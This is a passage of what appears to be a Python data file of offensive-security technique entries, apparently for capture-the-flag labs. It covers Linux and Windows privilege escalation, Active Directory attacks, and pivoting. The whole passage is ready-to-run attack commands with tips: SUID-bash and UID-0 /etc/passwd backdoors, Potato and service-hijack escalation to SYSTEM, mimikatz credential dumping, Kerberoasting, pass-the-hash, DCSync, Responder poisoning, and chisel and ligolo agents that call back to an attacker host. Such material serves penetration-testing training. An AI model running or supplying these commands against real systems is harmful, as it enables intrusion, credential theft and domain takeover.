    t("Linux Privesc", "Writable cron / PATH hijack", ["cron", "path-hijack", "privesc", "linux", "writable"],
      "cat /etc/crontab ; ls -la /etc/cron.*\n"
      "# root cron runs 'backup' with no absolute path and . in PATH:\n"
      "echo -e '#!/bin/bash\\ncp /bin/bash /tmp/rootbash; chmod +s /tmp/rootbash' > backup\n"
      "chmod +x backup",
      [("/etc/crontab", "scheduled jobs + the PATH they use"),
       ("no absolute path", "if cron calls 'backup' not '/usr/bin/backup', you win the name race"),
       ("chmod +s", "make a root-owned SUID bash: /tmp/rootbash -p gives root")],
      "A root job that runs a world-writable script, or resolves a command via a PATH you control, is a reliable root. The SUID-bash drop is the classic payload."),

    t("Linux Privesc", "Writable /etc/passwd", ["etc-passwd", "privesc", "linux", "writable", "root"],
      "openssl passwd -1 -salt x pass123\n"
      "echo 'hacker:$1$x$<hash>:0:0:root:/root:/bin/bash' >> /etc/passwd\n"
      "su hacker   # password: pass123",
      [("openssl passwd -1", "make an MD5-crypt hash for the new account"),
       ("...:0:0:...", "UID 0 and GID 0 = root"),
       ("su hacker", "switch to your new root-equivalent user")],
      "If /etc/passwd is writable you don't need to crack anything - add your own UID-0 user. Rare but instant."),

    t("Linux Privesc", "NFS no_root_squash root", ["nfs", "no-root-squash", "privesc", "suid", "linux"],
      "# target /etc/exports shows:  /share *(rw,no_root_squash)\n"
      "# on YOUR box (as root):\n"
      "mount -t nfs $IP:/share /mnt; cp /bin/bash /mnt/sh; chmod +s /mnt/sh\n"
      "# on target:  /share/sh -p",
      [("no_root_squash", "your remote root is treated as root on the share"),
       ("chmod +s as root", "create a root-owned SUID binary on the share"),
       ("/share/sh -p", "run it on the target - -p keeps the SUID privileges")],
      "When an export trusts remote root, you forge a SUID root binary from your own machine and execute it on the target. Bridges the Enumeration NFS finding to root."),

    t("Linux Privesc", "Kernel / sudo version exploits", ["kernel-exploit", "pwnkit", "dirtypipe", "sudo", "privesc", "cve"],
      "uname -a ; cat /etc/os-release\n"
      "sudo --version\n"
      "searchsploit linux kernel <version>",
      [("uname -a", "kernel version -> searchsploit"),
       ("sudo --version", "vuln to Baron Samedit CVE-2021-3156 if < 1.9.5p2"),
       ("notable", "PwnKit CVE-2021-4034 (pkexec), DirtyPipe 5.8-5.16.11")],
      "Last resort when config-based routes dry up, because kernel exploits can panic the box. PwnKit and Baron Samedit are near-universal on older images and very stable."),

    t("Linux Privesc", "Docker / lxd group escape", ["docker", "lxd", "group", "privesc", "linux", "container"],
      "id   # you're in 'docker' or 'lxd'\n"
      "docker run -v /:/mnt --rm -it alpine chroot /mnt sh",
      [("-v /:/mnt", "mount the host's root filesystem into the container"),
       ("chroot /mnt sh", "break into the host FS as root (container runs as root)")],
      "Membership of docker/lxd is root-equivalent by design - you mount the host disk and chroot in. Check 'id' on every foothold for these groups.")
]

# ---------------------------------------------------------------------------
# WINDOWS PRIVESC
# ---------------------------------------------------------------------------
TECHNIQUES += [
    t("Windows Privesc", "Check your privileges and token", ["whoami", "privesc", "windows", "token", "seimpersonate"],
      "whoami /priv\n"
      "whoami /all\n"
      "whoami /groups",
      [("/priv", "enabled privileges - SeImpersonate/SeBackup/SeRestore are gold"),
       ("/all", "groups + privileges + token in one view"),
       ("/groups", "group memberships (look for high-value SIDs)")],
      "Decides your route in one line. SeImpersonate -> Potato to SYSTEM; SeBackup/SeRestore -> read SAM; admin group -> UAC bypass."),

    t("Windows Privesc", "SeImpersonate to SYSTEM (Potato)", ["seimpersonate", "potato", "printspoofer", "godpotato", "privesc", "windows"],
      "PrintSpoofer64.exe -i -c cmd\n"
      "GodPotato -cmd \"cmd /c whoami\"",
      [("SeImpersonate", "the privilege these abuse (default on service accounts/IIS)"),
       ("PrintSpoofer -i -c cmd", "interactive SYSTEM cmd via the print spooler"),
       ("GodPotato", "works across modern Windows where JuicyPotato doesn't")],
      "Service accounts (IIS, MSSQL) almost always hold SeImpersonate. A Potato turns that into SYSTEM in seconds - the standard web-shell-to-SYSTEM jump on Windows."),

    t("Windows Privesc", "Automated enum: winPEAS / PowerUp / Seatbelt", ["winpeas", "powerup", "seatbelt", "privesc", "windows", "enumeration"],
      "winPEASx64.exe\n"
      "powershell -ep bypass -c \"Import-Module .\\PowerUp.ps1; Invoke-AllChecks\"",
      [("winPEAS", "catch-all: services, creds, patches, tokens"),
       ("PowerUp Invoke-AllChecks", "finds service/permission misconfigs and suggests the exploit"),
       ("-ep bypass", "skip the execution policy (it's not a security boundary)")],
      "Run one, read top to bottom. PowerUp is great because it names the exact abuse function to run next (e.g. Install-ServiceAbuse)."),

    t("Windows Privesc", "Service misconfigs (unquoted path / weak perms)", ["service", "unquoted-path", "privesc", "windows", "accesschk"],
      "wmic service get name,pathname,startmode | findstr /i \"auto\" | findstr /iv \"C:\\Windows\"\n"
      "accesschk.exe -uwcqv user *\n"
      "sc config <svc> binpath= \"C:\\Temp\\s.exe\" & sc start <svc>",
      [("unquoted path with spaces", "Windows tries C:\\Program.exe first - drop yours there"),
       ("accesschk -uwcqv", "find services your user can modify/start"),
       ("sc config binpath=", "repoint the service at your binary, then start it")],
      "If you can modify a service that runs as SYSTEM, you own SYSTEM. Unquoted paths and weak service ACLs are the two most common findings."),

    t("Windows Privesc", "Hunt stored credentials", ["credentials", "privesc", "windows", "gpp", "unattend", "registry"],
      "cmdkey /list\n"
      "reg query HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Winlogon\n"
      "findstr /si password *.xml *.ini *.txt *.config",
      [("cmdkey /list", "saved creds you can reuse with 'runas /savecred'"),
       ("Winlogon", "DefaultUserName/DefaultPassword for autologon"),
       ("findstr /si password", "recursively grep config files for passwords"),
       ("unattend.xml / Groups.xml", "deployment + GPP cPassword - decryptable with gpp-decrypt")],
      "Windows hides passwords everywhere: autologon registry keys, unattended-install files, GPP XML on SYSVOL, saved RDP creds. One find usually unlocks a higher-priv account."),

    t("Windows Privesc", "Dump secrets with mimikatz", ["mimikatz", "credentials", "windows", "lsass", "pass-the-hash", "privesc"],
      "privilege::debug\n"
      "sekurlsa::logonpasswords\n"
      "lsadump::sam",
      [("privilege::debug", "acquire SeDebug so you can read LSASS"),
       ("sekurlsa::logonpasswords", "pull plaintext/NTLM of logged-on users from memory"),
       ("lsadump::sam", "dump local account hashes from the SAM")],
      "Once you're admin/SYSTEM, mimikatz harvests the credentials of everyone who's logged in - which is how you move from one Windows box to the next.")
]

# ---------------------------------------------------------------------------
# ACTIVE DIRECTORY
# ---------------------------------------------------------------------------
TECHNIQUES += [
    t("Active Directory", "Map the domain with BloodHound", ["bloodhound", "sharphound", "active-directory", "enumeration", "attack-path"],
      "bloodhound-python -u user -p pass -d box.htb -ns $IP -c All\n"
      "# or on-host: SharpHound.exe -c All",
      [("-c All", "collect sessions, ACLs, group memberships, trusts"),
       ("bloodhound-python", "remote collector from Kali - no code on the target"),
       ("-ns", "the domain's DNS server (the DC)")],
      "Ingest the data into the BloodHound GUI and run 'Shortest paths to Domain Admins'. It turns a pile of ACLs into a clickable attack path - the backbone of AD work."),

    t("Active Directory", "Kerberoasting", ["kerberoast", "active-directory", "spn", "hashcat", "credentials"],
      "GetUserSPNs.py box.htb/user:pass -dc-ip $IP -request\n"
      "hashcat -m 13100 spn.hash rockyou.txt",
      [("GetUserSPNs -request", "ask the DC for TGS tickets of every service account"),
       ("-m 13100", "hashcat mode for the Kerberos TGS hash"),
       ("SPN", "service accounts' tickets are encrypted with their password hash")],
      "Any domain user can request service tickets, which are encrypted with the service account's password - crack offline, no lockout risk. Service accounts often have weak, static passwords and high privilege."),

    t("Active Directory", "AS-REP roasting", ["asreproast", "active-directory", "kerberos", "hashcat", "credentials"],
      "GetNPUsers.py box.htb/ -usersfile users.txt -no-pass -dc-ip $IP\n"
      "hashcat -m 18200 asrep.hash rockyou.txt",
      [("-no-pass", "no creds needed - target accounts with pre-auth disabled"),
       ("-usersfile", "list of users to test"),
       ("-m 18200", "hashcat mode for the AS-REP hash")],
      "Accounts with 'Do not require Kerberos pre-auth' leak a crackable hash to anyone, unauthenticated. Pure win if you have even a username list."),

    t("Active Directory", "Pass-the-Hash", ["pass-the-hash", "ntlm", "active-directory", "lateral-movement", "evil-winrm", "nxc"],
      "nxc smb $IP -u Administrator -H <NTLM> --local-auth\n"
      "evil-winrm -i $IP -u Administrator -H <NTLM>\n"
      "psexec.py -hashes :<NTLM> Administrator@$IP",
      [("-H <NTLM>", "authenticate with the hash - no plaintext needed"),
       ("evil-winrm", "interactive PowerShell over WinRM (5985)"),
       ("psexec.py -hashes", "SYSTEM shell over SMB using the hash")],
      "NTLM auth never needs the plaintext - the hash IS the credential. Dump a hash on one box, spray it across the domain. The core AD lateral move."),

    t("Active Directory", "DCSync (dump the domain)", ["dcsync", "secretsdump", "active-directory", "krbtgt", "ntds", "credentials"],
      "secretsdump.py box.htb/user:pass@$IP\n"
      "secretsdump.py -just-dc-ntlm box.htb/user:pass@$IP",
      [("secretsdump", "replicate password hashes from the DC"),
       ("-just-dc-ntlm", "only the domain NTLM hashes (incl. krbtgt and Administrator)"),
       ("needs", "Replication rights - Domain Admin, or an ACL that grants DS-Replication")],
      "The endgame: pull every hash in the domain, including krbtgt (Golden Ticket) and the domain Administrator. BloodHound shows you which account can do it."),

    t("Active Directory", "LLMNR poisoning with Responder", ["responder", "llmnr", "netntlm", "active-directory", "ntlmrelayx", "mitm"],
      "sudo responder -I tun0 -wv\n"
      "# crack what you catch:\n"
      "hashcat -m 5600 netntlmv2.hash rockyou.txt",
      [("-I tun0", "listen on the VPN/LAN interface"),
       ("-wv", "run the rogue WPAD + servers, verbose"),
       ("-m 5600", "hashcat mode for NetNTLMv2")],
      "Windows broadcasts name lookups (LLMNR/NBT-NS); Responder answers and captures the NetNTLMv2 auth. Crack it, or relay it with ntlmrelayx to a host where SMB signing is off.")
]

# ---------------------------------------------------------------------------
# PIVOTING & TUNNELING
# ---------------------------------------------------------------------------
TECHNIQUES += [
    t("Pivoting & Tunneling", "SSH port forwarding (L / R / D)", ["ssh", "port-forward", "pivoting", "tunnel", "proxychains"],
      "ssh -L 8080:127.0.0.1:80 user@$IP     # local: reach target's internal :80 at your :8080\n"
      "ssh -R 9001:127.0.0.1:9001 user@$IP   # remote: expose YOUR service to the target\n"
      "ssh -D 1080 user@$IP                  # dynamic: a SOCKS proxy over SSH",
      [("-L local:host:port", "forward a local port to a host reachable FROM the server"),
       ("-R remote:host:port", "forward a port on the server back to you"),
       ("-D 1080", "SOCKS proxy - send any tool through the pivot via proxychains")],
      "When a foothold can reach a second network you can't, SSH tunnels bridge it with zero extra tooling. -D + proxychains is the most flexible: run nmap/ffuf against the inner net."),

    t("Pivoting & Tunneling", "proxychains + SOCKS", ["proxychains", "socks", "pivoting", "tunnel", "nmap"],
      "# /etc/proxychains4.conf  ->  socks5 127.0.0.1 1080\n"
      "proxychains -q nmap -sT -Pn -p 445,3389 172.16.0.5\n"
      "proxychains -q evil-winrm -i 172.16.0.5 -u user -p pass",
      [("socks5 127.0.0.1 1080", "point proxychains at your tunnel's SOCKS port"),
       ("-sT -Pn", "TCP connect + no ping - the only scan types that survive a proxy"),
       ("-q", "quiet proxychains' per-connection chatter")],
      "The glue that sends ordinary tools through a pivot. Remember: only full TCP-connect works through SOCKS, so no -sS, no UDP, and no ICMP host discovery."),

    t("Pivoting & Tunneling", "chisel reverse SOCKS", ["chisel", "pivoting", "socks", "tunnel", "reverse"],
      "# you (server):\n"
      "./chisel server -p 8000 --reverse\n"
      "# target (client):\n"
      "./chisel client 10.10.14.x:8000 R:socks",
      [("server --reverse", "accept reverse tunnels back to you"),
       ("client ... R:socks", "the target dials out and gives you a SOCKS proxy on :1080"),
       ("reverse", "the target connects to YOU - survives inbound firewalls")],
      "When you can't SSH into the pivot (Windows, no creds), chisel builds the SOCKS tunnel over a single outbound HTTP connection. Pair with proxychains exactly like SSH -D."),

    t("Pivoting & Tunneling", "ligolo-ng (tun-based pivot)", ["ligolo", "pivoting", "tunnel", "tun", "socks"],
      "# you:\n"
      "sudo ip tuntap add user $USER mode tun ligolo; sudo ip link set ligolo up\n"
      "./proxy -selfcert\n"
      "# target:\n"
      "./agent -connect 10.10.14.x:11601 -ignore-cert",
      [("ip tuntap ... ligolo", "create a tun interface for the remote network"),
       ("proxy -selfcert", "your listener with a throwaway TLS cert"),
       ("agent -connect", "the target connects back; add its subnet as a route")],
      "The modern favourite: no proxychains, no SOCKS quirks. After adding a route to the target's subnet, every tool reaches the inner network natively - nmap -sS and all."),

    t("Pivoting & Tunneling", "Windows netsh port forward", ["netsh", "port-forward", "windows", "pivoting", "portproxy"],
      "netsh interface portproxy add v4tov4 listenport=3389 listenaddress=0.0.0.0 connectport=3389 connectaddress=172.16.0.5",
      [("portproxy add v4tov4", "forward an IPv4 port to another IPv4 host"),
       ("listenport/listenaddress", "what to open on the compromised Windows box"),
       ("connectport/connectaddress", "the internal host:port to reach")],
      "A native Windows pivot when you can't drop chisel/ligolo. Opens a forwarder on the compromised host so you reach a deeper box through it (don't forget the firewall rule).")
]

# ---------------------------------------------------------------------------
# EXTRAS (common footholds that fill real gaps)
# ---------------------------------------------------------------------------
TECHNIQUES += [
    t("Enumeration", "MSSQL foothold & xp_cmdshell", ["mssql", "mssqlclient", "xp-cmdshell", "database", "rce", "impacket"],
      "mssqlclient.py box.htb/user:pass@$IP -windows-auth\n"
      "SQL> EXEC sp_configure 'show advanced options',1; RECONFIGURE;\n"
      "SQL> EXEC sp_configure 'xp_cmdshell',1; RECONFIGURE;\n"
      "SQL> EXEC xp_cmdshell 'whoami';",
      [("mssqlclient.py -windows-auth", "log into MSSQL (1433) with domain/local creds"),
       ("sp_configure 'xp_cmdshell',1", "re-enable the command-exec stored procedure"),
       ("EXEC xp_cmdshell 'cmd'", "run OS commands as the SQL service account")],
      "MSSQL service accounts usually hold SeImpersonate, so xp_cmdshell RCE feeds straight into a Potato to SYSTEM. Also try 'enable_xp_cmdshell' in nxc's mssql module."),

    t("Access & Shells", "WinRM shell with evil-winrm", ["evil-winrm", "winrm", "windows", "shell", "5985", "lateral-movement"],
      "evil-winrm -i $IP -u user -p pass\n"
      "evil-winrm -i $IP -u user -H <NTLM>\n"
      "*Evil-WinRM* PS> upload linpeas.exe   ;   download loot.txt",
      [("-i / -u / -p", "target / user / password"),
       ("-H <NTLM>", "pass-the-hash instead of a password"),
       ("upload / download", "built-in file transfer over the WinRM channel")],
      "The clean way onto a Windows box when the user is in Remote Management Users (port 5985). Full PowerShell with upload/download baked in - no shell-stabilising needed."),

    t("Access & Shells", "RDP from Kali with xfreerdp", ["rdp", "xfreerdp", "windows", "3389", "pass-the-hash", "gui"],
      "xfreerdp /u:user /p:pass /v:$IP /dynamic-resolution +clipboard /drive:share,.\n"
      "xfreerdp /u:Administrator /pth:<NTLM> /v:$IP",
      [("/u /p /v", "user / password / target"),
       ("/pth:<NTLM>", "pass-the-hash over RDP (if Restricted Admin is on)"),
       ("+clipboard", "share the clipboard - paste commands straight in"),
       ("/drive:share,.", "mount your current dir as a drive inside the session")],
      "A GUI session is sometimes the only way to reach a local-only app or finish a privesc that needs a desktop. The mounted drive is the fastest way to move tools in and loot out.")
]

